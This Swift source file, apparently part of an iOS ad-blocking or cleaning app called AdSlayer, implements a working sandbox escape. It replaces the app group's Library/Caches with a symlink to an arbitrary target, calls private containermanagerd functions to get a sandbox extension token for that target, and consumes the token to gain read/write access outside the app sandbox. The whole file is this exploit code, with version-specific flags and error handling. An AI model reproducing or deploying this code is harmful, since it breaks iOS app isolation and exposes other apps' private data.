//
//  QueryEngine.swift
//  AdSlayerCore
//
//  Egress primitive for iOS 26.x:
//    - worse_query  : App Group + class-7 MCM part-path query -> sandbox extension token
//
//  These grant filesystem read/write outside the app sandbox.
//  They give NO kernel primitive, NO task port, NO process injection.
//
//  worse_query flow (mirrors upstream forcequitOS/worse_query):
//    1. your App Group's Library/Caches is removed and replaced with a symlink
//       pointing at the target path;
//    2. a class-7 (appGroup) container query with part 3 (Library/Caches) is
//       issued to containermanagerd, which resolves the symlink and signs a
//       sandbox extension for the *target*;
//    3. sandbox_extension_consume() activates it;
//    4. clean_symlink() restores Library/Caches as a real directory.
//
//  Flags differ by OS: iOS 26.x needs 0x0000000800000000,
//  iOS 27+ uses 0x0000008000000000.
//

import Foundation
import Darwin
import Security

public final class MCM: @unchecked Sendable {
    public static let classAppContainer: UInt64 = 7
    public static let partCaches: UInt64 = 3
    /// iOS 26.x App Group access flags (alt_flags = true in upstream).
    public static let flagsIOS26: UInt64 = 0x0000000800000000
    /// iOS 27+ default flags (alt_flags = false in upstream).
    public static let flagsDefault: UInt64 = 0x0000008000000000

    /// 最近一次 init?() 失败的原因（打不开哪个库 / 缺哪个符号），供日志定位用。
    nonisolated(unsafe) public static var initFailureReason: String?

    private typealias Ptr = UnsafeMutableRawPointer

    private let queryCreate: @convention(c) () -> Ptr?
    private let setClass: @convention(c) (Ptr, UInt64) -> Void
    private let setGroupIds: @convention(c) (Ptr, Ptr) -> Void
    private let setPart: @convention(c) (Ptr, UInt64) -> Void
    private let setFlags: @convention(c) (Ptr, UInt64) -> Void
    private let getSingleResult: @convention(c) (Ptr) -> Ptr?
    /// 返回 malloc 分配的 NUL 结尾 token 字符串，调用方必须 free()（不是 xpc 对象，
    /// 误用 xpc_release 会在第一次成功 mint 时崩溃——以官方 worse_query.m 为准）。
    private let copySandboxToken: @convention(c) (Ptr) -> UnsafeMutablePointer<CChar>?
    private let queryFree: @convention(c) (Ptr) -> Void
    private let xpcStringCreate: @convention(c) (UnsafePointer<CChar>) -> Ptr?
    private let xpcRelease: @convention(c) (Ptr) -> Void
    private let consume: @convention(c) (UnsafePointer<CChar>) -> Int64
    private let releaseExt: @convention(c) (Int64) -> Int32

    /// 当前持有的沙盒扩展句柄集合。并发扫描时每个容器可能各自持有一个句柄，
    /// 由调用方通过 `release(handle:)` 单独释放；`release()` 释放全部句柄。
    private let handlesLock = NSLock()
    private var activeHandles: Set<Int64> = []
    /// 每次 mint 一次性创建的等待对象：后台线程写入结果并 signal。
    /// 超时后该对象不再被等待方引用（由后台线程持有到它结束），不会污染下一次 mint。
    private final class QueryCall: @unchecked Sendable {
        let sem = DispatchSemaphore(value: 0)
        let lock = NSLock()
        let q: Ptr
        let gid: Ptr
        var result: Ptr? = nil
        var orphaned = false

        init(_ q: Ptr, gid: Ptr) { self.q = q; self.gid = gid }
    }
    /// 串行队列：同一 MCM 实例的 mint 不可并发（共享 App Group 的 Library/Caches 路径）。
    private let mintQueue = DispatchQueue(label: "com.adslayer.core.mcm.mint")

    public init?() {
        // 私有符号在 libsystem_containermanager 里，只能 dlopen + dlsym；
        // 公开符号（xpc_* / sandbox_extension_*）先查 RTLD_DEFAULT（进程里已加载），
        // 找不到再回退到库路径——与官方 worse_query.m 的解析方式一致，少一个失败点。
        guard let cm = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL) else {
            Self.initFailureReason = "dlopen libsystem_containermanager failed"
            return nil
        }
        let rtldDefault = UnsafeMutableRawPointer(bitPattern: -2)   // RTLD_DEFAULT
        var missing: [String] = []

        func fromLib<T>(_ name: String, _ handle: UnsafeMutableRawPointer?, as type: T.Type) -> T? {
            guard let p = dlsym(handle, name) else { missing.append(name); return nil }
            return unsafeBitCast(p, to: type)
        }
        func fromProcess<T>(_ name: String, fallbackLibs: [String], as type: T.Type) -> T? {
            if let p = dlsym(rtldDefault, name) {
                return unsafeBitCast(p, to: type)
            }
            for lib in fallbackLibs {
                if let h = dlopen(lib, RTLD_NOW | RTLD_LOCAL), let p = dlsym(h, name) {
                    return unsafeBitCast(p, to: type)
                }
            }
            missing.append(name)
            return nil
        }

        guard let f0 = fromLib("container_query_create", cm, as: (@convention(c) () -> Ptr?).self),
              let f1 = fromLib("container_query_set_class", cm, as: (@convention(c) (Ptr, UInt64) -> Void).self),
              let f2 = fromLib("container_query_set_group_identifiers", cm, as: (@convention(c) (Ptr, Ptr) -> Void).self),
              let f3 = fromLib("container_query_operation_set_part", cm, as: (@convention(c) (Ptr, UInt64) -> Void).self),
              let f4 = fromLib("container_query_operation_set_flags", cm, as: (@convention(c) (Ptr, UInt64) -> Void).self),
              let f5 = fromLib("container_query_get_single_result", cm, as: (@convention(c) (Ptr) -> Ptr?).self),
              let f6 = fromLib("container_copy_sandbox_token", cm, as: (@convention(c) (Ptr) -> UnsafeMutablePointer<CChar>?).self),
              let f7 = fromLib("container_query_free", cm, as: (@convention(c) (Ptr) -> Void).self),
              let xs = fromProcess("xpc_string_create", fallbackLibs: ["/usr/lib/system/libxpc.dylib"], as: (@convention(c) (UnsafePointer<CChar>) -> Ptr?).self),
              let xr = fromProcess("xpc_release", fallbackLibs: ["/usr/lib/system/libxpc.dylib"], as: (@convention(c) (Ptr) -> Void).self),
              // sandbox_extension_* 在 libsystem_sandbox.dylib；libSystem.B 只作最后回落。
              let sc = fromProcess("sandbox_extension_consume", fallbackLibs: ["/usr/lib/system/libsystem_sandbox.dylib", "/usr/lib/libSystem.B.dylib"], as: (@convention(c) (UnsafePointer<CChar>) -> Int64).self),
              let sr = fromProcess("sandbox_extension_release", fallbackLibs: ["/usr/lib/system/libsystem_sandbox.dylib", "/usr/lib/libSystem.B.dylib"], as: (@convention(c) (Int64) -> Int32).self)
        else {
            Self.initFailureReason = "missing symbols: " + missing.joined(separator: ", ")
            return nil
        }
        Self.initFailureReason = nil

        queryCreate = f0; setClass = f1; setGroupIds = f2; setPart = f3; setFlags = f4
        getSingleResult = f5; copySandboxToken = f6; queryFree = f7
        xpcStringCreate = xs; xpcRelease = xr; consume = sc; releaseExt = sr
    }

    /// 读取自身签名里的第一个 App Group（用于免手动配置）。
    /// SecTaskCreateFromSelf / SecTaskCopyValueForEntitlement 不在公开 Swift 接口里，
    /// 这两个符号位于 Security.framework，运行时 dlsym 解析。
    /// 所有 C 指针都按 `UnsafeMutableRawPointer?` 传递，避免 `@convention(c)` 对 CF 类型的限制。
    public static func entitlementsAppGroups() -> [String] {
        // CFStringCreateWithCString(CFAllocatorRef, const char *, CFStringEncoding) -> CFStringRef
        // 3 个参数；之前误写成 4 个参数会导致调用约定错位（崩溃）。
        typealias CreateFn = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
        typealias CopyFn = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
        typealias CFStringCreateFn = @convention(c) (UnsafeMutableRawPointer?, UnsafePointer<CChar>?, UInt32) -> UnsafeMutableRawPointer?
        typealias CFReleaseFn = @convention(c) (UnsafeMutableRawPointer?) -> Void

        guard let h = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY),
              let cf = dlopen("/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation", RTLD_LAZY),
              let createPtr = dlsym(h, "SecTaskCreateFromSelf"),
              let copyPtr = dlsym(h, "SecTaskCopyValueForEntitlement"),
              let cfStrPtr = dlsym(cf, "CFStringCreateWithCString"),
              let cfRelPtr = dlsym(cf, "CFRelease")
        else { return [] }

        let create = unsafeBitCast(createPtr, to: CreateFn.self)
        let copy = unsafeBitCast(copyPtr, to: CopyFn.self)
        let cfStringCreate = unsafeBitCast(cfStrPtr, to: CFStringCreateFn.self)
        let cfRelease = unsafeBitCast(cfRelPtr, to: CFReleaseFn.self)

        guard let task = create(nil) else { return [] }
        defer { cfRelease(task) }

        // kCFStringEncodingUTF8 = 0x08000100
        let key: UnsafeMutableRawPointer? = "com.apple.security.application-groups".withCString { cstr in
            cfStringCreate(nil, cstr, 0x08000100)
        }
        guard let key = key else { return [] }
        defer { cfRelease(key) }

        guard let raw = copy(task, key, nil) else { return [] }
        // Copy 规则：调用方持有 +1，takeRetainedValue 接管所有权；先转 NSArray 再取 String，
        // 避免 CFArray -> [String] 直接条件桥接在不同系统上的边界差异。
        let value = Unmanaged<AnyObject>.fromOpaque(raw).takeRetainedValue()
        guard let arr = value as? NSArray else { return [] }
        return arr.compactMap { $0 as? String }
    }

    /// 官方 worse_query 的 flag 选择规则：
    ///   仅当目标路径在 Shared/AppGroup 下且系统为 iOS 26.x 时用 alt flags；
    ///   访问 App 数据容器（/var/mobile/Containers/Data/Application/...）无论 26/27 都用默认 flags。
    /// 本 App 扫的都是 App 数据容器，所以默认走 flagsDefault。
    static func flags(forTarget path: String) -> UInt64 {
        // 官方 worse_query/ContentView.swift 的原规则：
        //   path.contains("/var/mobile/Containers/Shared/AppGroup") && majorVersion == 26
        // 才用 alt flags；其余（含 iOS 27 的 AppGroup、所有 App 数据容器）用默认 flags。
        let major = ProcessInfo.processInfo.operatingSystemVersion.majorVersion
        if major == 26 && path.contains("/var/mobile/Containers/Shared/AppGroup") {
            return flagsIOS26
        }
        return flagsDefault
    }

    /// 把 mint 的负返回值翻译成可读原因（日志 / 错误提示用）。
    public static func describe(_ code: Int64) -> String {
        switch code {
        case -1: return "App Group 容器不可用（签名未包含该 App Group，或 entitlement 与代码不一致）"
        case -2: return "App Group 标识字符串创建失败"
        case -3: return "container_query_create 失败"
        case -4: return "Library/Caches 软链创建失败"
        case -5: return "containermanagerd 拒绝查询（目标不存在 / flags 不匹配）"
        case -6: return "kernel 未签发 sandbox token"
        case -7: return "sandbox_extension_consume 失败"
        case -8: return "查询超时"
        case -255: return "目标路径不存在或无法 lstat"
        default: return "未知错误"
        }
    }

    private static func groupRootURL(_ group: String) -> URL? {
        FileManager.default.containerURL(forSecurityApplicationGroupIdentifier: group)
    }

    /// 自己 App Group 容器的 Library/Caches 真实路径。
    public static func groupCachesPath(_ group: String) -> String? {
        groupRootURL(group)?.appendingPathComponent("Library/Caches").path
    }

    /// 把 App Group 的 Library/Caches 还原成真实目录（删掉软链并重建）。
    private static func cleanSymlink(_ group: String) {
        guard let root = groupRootURL(group) else { return }
        let caches = root.appendingPathComponent("Library/Caches")
        let fm = FileManager.default
        try? fm.removeItem(at: caches)
        // withIntermediateDirectories: 首次运行时 Library 可能还不存在。
        try? fm.createDirectory(at: caches, withIntermediateDirectories: true, attributes: nil)
    }

    /// worse_query 主流程：换取对 `targetPath` 的沙盒扩展并消费。
    /// - Parameters:
    ///   - groupId: 自己签名里的 App Group（必需）
    ///   - targetPath: 想访问的目标绝对路径（如某 App 的容器目录）
    ///   - altFlags: 传入 nil 时按「目标路径 + 系统版本」自动选择（对齐官方实现）
    /// - Returns: ≥0 为扩展句柄（保持有效直到 release）；负值为错误码（对齐上游）：
    ///   -255 目标不存在（lstat 失败）/ -1 App Group 不可用 / -2 group id 字符串创建失败 /
    ///   -3 query 创建失败 / -4 建软链失败 / -5 containermanagerd 拒绝查询 /
    ///   -6 未签发 token / -7 扩展消费失败 / -8 查询超时
    public func mint(groupId: String, targetPath: String, altFlags: Bool? = nil) -> Int64 {
        mintQueue.sync { self.mintLocked(groupId: groupId, targetPath: targetPath, altFlags: altFlags) }
    }

    private func mintLocked(groupId: String, targetPath: String, altFlags: Bool?) -> Int64 {
        // lstat 预检：目标必须存在且可 stat（worse_query 也要先 lstat）
        var st = stat()
        guard lstat(targetPath, &st) == 0 else { return -255 }

        guard let cachesPath = Self.groupCachesPath(groupId) else { return -1 }

        let flags: UInt64
        if let alt = altFlags {
            flags = alt ? Self.flagsIOS26 : Self.flagsDefault
        } else {
            flags = Self.flags(forTarget: targetPath)
        }

        guard let q = queryCreate() else { return -3 }
        // q 的释放归属：正常路径在本函数结束时 queryFree；若 get_single_result 超时，
        // 由后台线程在它返回后释放（叫 orphaned），本函数不再触碰 q。
        var handedOffToWorker = false
        var gidToRelease: Ptr?
        defer {
            // 先释放 query，再释放 group 标识 xpc 对象——query 不保证 retain 它。
            if !handedOffToWorker {
                queryFree(q)
                if let g = gidToRelease { xpcRelease(g) }
            }
        }

        setClass(q, Self.classAppContainer)
        guard let gid = groupId.withCString({ xpcStringCreate($0) }) else { return -2 }
        gidToRelease = gid
        setGroupIds(q, gid)
        setPart(q, Self.partCaches)
        setFlags(q, flags)

        // —— 核心诡计：把自己的 Library/Caches 换成指向目标的符号链接 ——
        let fm = FileManager.default
        // Library/Caches 的父目录必须存在，否则软链创建失败（新装 App 首次运行可能还没有）。
        try? fm.createDirectory(atPath: (cachesPath as NSString).deletingLastPathComponent,
                                withIntermediateDirectories: true, attributes: nil)
        try? fm.removeItem(atPath: cachesPath)
        guard (try? fm.createSymbolicLink(atPath: cachesPath, withDestinationPath: targetPath)) != nil else {
            // 软链没建成也要把 Caches 还原，避免把 App Group 搞坏（下次调用会失败）。
            Self.cleanSymlink(groupId)
            return -4
        }
        // 无论成功、失败还是超时，离开函数前都必须把 Library/Caches 还原成真实目录。
        defer { Self.cleanSymlink(groupId) }

        // 目标 part 是软链时 get_single_result 可能阻塞，放到后台线程并设超时。
        // 每次 mint 使用独立的 QueryCall，迟到的结果不会污染下一次调用。
        // 后台线程在 get_single_result 返回后才释放 q（超时时由它负责，避免 UAF）。
        let call = QueryCall(q, gid: gid)
        DispatchQueue.global(qos: .userInitiated).async { [self] in
            let r = getSingleResult(call.q)
            call.lock.lock()
            call.result = r
            let mine = call.orphaned
            call.lock.unlock()
            if mine {
                // 超时后由后台线程负责释放（query 先于 gid）。
                queryFree(call.q)
                xpcRelease(call.gid)
            }
            call.sem.signal()
        }
        if call.sem.wait(timeout: .now() + 8) == .timedOut {
            call.lock.lock()
            if call.result == nil {
                // 后台线程仍在 get_single_result 里：把 q 交给它，返回后由它 queryFree。
                call.orphaned = true
                handedOffToWorker = true
            }
            call.lock.unlock()
            return -8
        }
        call.lock.lock()
        let res = call.result
        call.lock.unlock()
        guard let res = res else { return -5 }

        guard let token = copySandboxToken(res) else { return -6 }
        defer { free(token) }   // malloc 字符串，必须 free（不是 xpc 对象）

        let handle = consume(token)
        guard handle >= 0 else { return -7 }
        handlesLock.lock()
        activeHandles.insert(handle)
        handlesLock.unlock()
        return handle
    }

    /// 当前仍有效的扩展句柄数量（调试 / 测试用）。
    public var activeHandleCount: Int {
        handlesLock.lock()
        defer { handlesLock.unlock() }
        return activeHandles.count
    }

    /// 释放单个句柄（并发扫描时每个容器一个句柄，扫完即释放）。
    public func release(handle: Int64) {
        guard handle >= 0 else { return }
        handlesLock.lock()
        let existed = activeHandles.remove(handle) != nil
        handlesLock.unlock()
        if existed { _ = releaseExt(handle) }
    }

    /// 释放本实例持有的全部句柄（异常路径 / 退出时的兜底）。
    public func release() {
        handlesLock.lock()
        let all = activeHandles
        activeHandles.removeAll()
        handlesLock.unlock()
        for h in all { _ = releaseExt(h) }
    }
}
